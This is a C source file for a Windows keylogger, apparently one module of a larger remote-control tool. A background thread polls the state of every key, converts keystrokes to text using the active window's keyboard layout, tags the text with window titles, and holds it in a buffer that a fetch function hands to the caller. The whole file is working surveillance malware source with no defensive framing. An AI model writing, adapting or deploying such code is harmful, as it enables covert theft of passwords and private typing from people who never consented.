#include "keylog.h"

#include <stdio.h>
#include <stdlib.h>
#include <string.h>

#define KL_CAP (256u * 1024u)

static CRITICAL_SECTION g_kl_cs;
static int g_kl_cs_ready = 0;
static char *g_kl_buf = NULL;
static size_t g_kl_len = 0;

static HANDLE g_kl_thread = NULL;
static HANDLE g_kl_stop = NULL;
static volatile LONG g_kl_run = 0;

static void kl_ensure_cs(void)
{
    if (!g_kl_cs_ready) {
        InitializeCriticalSection(&g_kl_cs);
        g_kl_cs_ready = 1;
    }
}

static void kl_append(const char *s, size_t n)
{
    if (!s || n == 0)
        return;
    kl_ensure_cs();

    EnterCriticalSection(&g_kl_cs);
    if (!g_kl_buf) {
        g_kl_buf = (char *)malloc(KL_CAP);
        if (!g_kl_buf) {
            LeaveCriticalSection(&g_kl_cs);
            return;
        }
        g_kl_len = 0;
    }

    if (n >= (size_t)KL_CAP) {
        s += n - (size_t)KL_CAP;
        n = (size_t)KL_CAP;
        g_kl_len = 0;
    } else if (g_kl_len + n > (size_t)KL_CAP) {
        size_t drop = g_kl_len + n - (size_t)KL_CAP;
        if (drop > g_kl_len)
            drop = g_kl_len;
        memmove(g_kl_buf, g_kl_buf + drop, g_kl_len - drop);
        g_kl_len -= drop;
    }

    memcpy(g_kl_buf + g_kl_len, s, n);
    g_kl_len += n;
    LeaveCriticalSection(&g_kl_cs);
}

static const char *special_key(unsigned int vk, char *tmp, size_t cap)
{
    switch (vk) {
    case VK_RETURN:   return "ENTER";
    case VK_ESCAPE:   return "ESC";
    case VK_TAB:      return "TAB";
    case VK_BACK:     return "BS";
    case VK_DELETE:   return "DEL";
    case VK_LEFT:     return "LEFT";
    case VK_RIGHT:    return "RIGHT";
    case VK_UP:       return "UP";
    case VK_DOWN:     return "DOWN";
    case VK_HOME:     return "HOME";
    case VK_END:      return "END";
    case VK_PRIOR:    return "PGUP";
    case VK_NEXT:     return "PGDN";
    case VK_INSERT:   return "INS";
    case VK_SNAPSHOT: return "PRTSC";
    case VK_LWIN:
    case VK_RWIN:     return "WIN";
    case VK_APPS:     return "MENU";
    case VK_PAUSE:    return "PAUSE";
    default:
        break;
    }
    if (vk >= VK_F1 && vk <= VK_F24) {
        _snprintf(tmp, cap, "F%u", vk - VK_F1 + 1);
        tmp[cap - 1] = '\0';
        return tmp;
    }
    return NULL;
}

static int kl_to_unicode(unsigned int vk, wchar_t *out, int cap)
{
    BYTE ks[256];
    HWND fg;
    DWORD fgThread = 0, self;
    HKL hkl;
    int attached = 0;
    UINT sc;
    int r;
    int i;

    for (i = 0; i < 256; i++) {
        SHORT s = GetAsyncKeyState(i);
        ks[i] = (BYTE)(((s & 0x8000) ? 0x80 : 0) | ((s & 0x0001) ? 0x01 : 0));
    }

    sc = MapVirtualKeyExW(vk, MAPVK_VK_TO_VSC, NULL);
    if (sc == 0)
        sc = MapVirtualKeyW(vk, MAPVK_VK_TO_VSC);

    fg = GetForegroundWindow();
    if (fg)
        fgThread = GetWindowThreadProcessId(fg, NULL);
    self = GetCurrentThreadId();

    if (fgThread && fgThread != self)
        attached = AttachThreadInput(self, fgThread, TRUE) ? 1 : 0;

    hkl = GetKeyboardLayout(fgThread ? fgThread : self);
    memset(out, 0, (size_t)cap * sizeof(wchar_t));
    r = ToUnicodeEx(vk, sc, ks, out, cap - 1, 0, hkl);

    if (attached)
        AttachThreadInput(self, fgThread, FALSE);

    if (r < 0)
        return 0;              /* dead key */
    return r;
}

static void kl_fallback(unsigned int vk, char *tmp, size_t cap)
{
    int shift = (GetAsyncKeyState(VK_SHIFT) & 0x8000) != 0;
    int caps = (GetAsyncKeyState(VK_CAPITAL) & 0x0001) != 0;

    (void)cap;
    if (vk >= 'A' && vk <= 'Z') {
        int up = shift ^ caps;
        tmp[0] = (char)((up ? 'A' : 'a') + (vk - 'A'));
        tmp[1] = '\0';
        kl_append(tmp, 1);
        return;
    }
    if (vk >= '0' && vk <= '9') {
        static const char *const unshifted = "0123456789";
        static const char *const shifted = ")!@#$%^&*(";
        char c = shift ? shifted[vk - '0'] : unshifted[vk - '0'];
        tmp[0] = c;
        tmp[1] = '\0';
        kl_append(tmp, 1);
        return;
    }
    if (vk == VK_SPACE) {
        tmp[0] = ' ';
        tmp[1] = '\0';
        kl_append(tmp, 1);
        return;
    }
}

static void kl_on_key(unsigned int vk)
{
    char tmp[32];
    const char *sp;
    wchar_t wbuf[64];
    int n;
    char *u;

    if (vk < 1 || vk > 254)
        return;

    switch (vk) {
    case VK_SHIFT:
    case VK_LSHIFT:
    case VK_RSHIFT:
    case VK_CONTROL:
    case VK_LCONTROL:
    case VK_RCONTROL:
    case VK_MENU:
    case VK_LMENU:
    case VK_RMENU:
    case VK_CAPITAL:
    case VK_NUMLOCK:
    case VK_SCROLL:
        return;
    default:
        break;
    }

    sp = special_key(vk, tmp, sizeof(tmp));
    if (sp) {
        char b[32];
        int m = _snprintf(b, sizeof(b), "[%s]", sp);
        if (m > 0)
            kl_append(b, (size_t)m);
        return;
    }

    n = kl_to_unicode(vk, wbuf, 64);
    if (n > 0) {
        int i;
        /* ENTER/TAB özel biçimde verildi; \r ve \t'i atla */
        for (i = 0; i < n; i++) {
            if (wbuf[i] == L'\r' || wbuf[i] == L'\n' || wbuf[i] == L'\t')
                wbuf[i] = 0;
        }
        u = util_wide_to_utf8(wbuf);
        if (u) {
            size_t ln = strlen(u);
            if (ln > 0)
                kl_append(u, ln);
            free(u);
            return;
        }
    }

    kl_fallback(vk, tmp, sizeof(tmp));
}

static DWORD WINAPI kl_thread(LPVOID arg)
{
    unsigned char prev[256];
    wchar_t lastTitle[256];

    (void)arg;
    memset(prev, 0, sizeof(prev));
    lastTitle[0] = L'\0';

    for (;;) {
        HWND fg;
        wchar_t title[256];
        int vk;

        if (WaitForSingleObject(g_kl_stop, 20) != WAIT_TIMEOUT)
            break;

        fg = GetForegroundWindow();
        title[0] = L'\0';
        if (fg)
            GetWindowTextW(fg, title, 255);
        title[255] = L'\0';
        if (title[0] && lstrcmpW(title, lastTitle) != 0) {
            lstrcpynW(lastTitle, title, 256);
            {
                char *u = util_wide_to_utf8(title);
                if (u) {
                    util_sanitize(u);
                    kl_append("\n[", 2);
                    kl_append(u, strlen(u));
                    kl_append("]\n", 2);
                    free(u);
                }
            }
        }

        for (vk = 1; vk < 256; vk++) {
            SHORT s = GetAsyncKeyState(vk);
            int down = (s & 0x8000) != 0;
            if (down && !prev[vk])
                kl_on_key((unsigned int)vk);
            prev[vk] = (unsigned char)(down ? 1 : 0);
        }
    }
    return 0;
}

void keylog_start(void)
{
    kl_ensure_cs();
    if (InterlockedCompareExchange(&g_kl_run, 1, 0) != 0)
        return;

    g_kl_stop = CreateEventW(NULL, TRUE, FALSE, NULL);
    if (!g_kl_stop) {
        InterlockedExchange(&g_kl_run, 0);
        return;
    }
    g_kl_thread = CreateThread(NULL, 0, kl_thread, NULL, 0, NULL);
    if (!g_kl_thread) {
        CloseHandle(g_kl_stop);
        g_kl_stop = NULL;
        InterlockedExchange(&g_kl_run, 0);
    }
}

void keylog_stop(void)
{
    if (InterlockedExchange(&g_kl_run, 0) == 0)
        return;
    if (g_kl_stop)
        SetEvent(g_kl_stop);
    if (g_kl_thread) {
        WaitForSingleObject(g_kl_thread, 5000);
        CloseHandle(g_kl_thread);
        g_kl_thread = NULL;
    }
    if (g_kl_stop) {
        CloseHandle(g_kl_stop);
        g_kl_stop = NULL;
    }
}

int keylog_fetch(char **out, size_t *len)
{
    char *buf;

    if (!out || !len)
        return -1;
    *out = NULL;
    *len = 0;

    kl_ensure_cs();
    EnterCriticalSection(&g_kl_cs);

    buf = (char *)malloc(g_kl_len + 1);
    if (!buf) {
        LeaveCriticalSection(&g_kl_cs);
        return -1;
    }
    if (g_kl_len && g_kl_buf)
        memcpy(buf, g_kl_buf, g_kl_len);
    buf[g_kl_len] = '\0';
    g_kl_len = 0;

    LeaveCriticalSection(&g_kl_cs);

    *out = buf;
    *len = strlen(buf);
    return 0;
}
